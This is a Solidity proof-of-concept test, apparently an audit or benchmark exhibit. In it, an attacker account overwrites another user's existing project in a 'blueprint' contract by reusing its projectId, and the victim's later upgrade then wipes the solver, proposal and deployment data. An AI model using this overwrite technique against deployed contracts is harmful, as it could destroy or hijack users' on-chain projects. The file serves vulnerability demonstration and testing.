// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_533_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address alice = address(0xA11CE1);
        address bob = address(0xB0B);
        _attacker(bob);

        // Alice creates a project and associates a deployment request with it.
        vm.prank(alice);
        blueprint.createProjectIDAndDeploymentRequest(projectId, "base64Proposal", "serverURL");

        // Bob attempts to overwrite the existing project via createProjectIDAndProposalRequest.
        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            projectId,
            "base64RecParam",
            "serverURL"
        );
        bool ok = _bypass("overwriteExistingProject", address(blueprint), data);
        assertTrue(ok, "overwrite did not succeed");

        // Downstream state transition: Alice upgrades the project after Bob's overwrite.
        vm.prank(alice);
        blueprint.upgradeProject(projectId);

        (address solver, bytes32 proposalId, bytes32[] memory depIds) = blueprint.getProjectInfo(projectId);
        assertEq(solver, address(0), "solver not reset");
        assertEq(proposalId, bytes32(0), "proposal not reset");
        assertEq(depIds.length, 0, "deployment list not empty");
    }
}
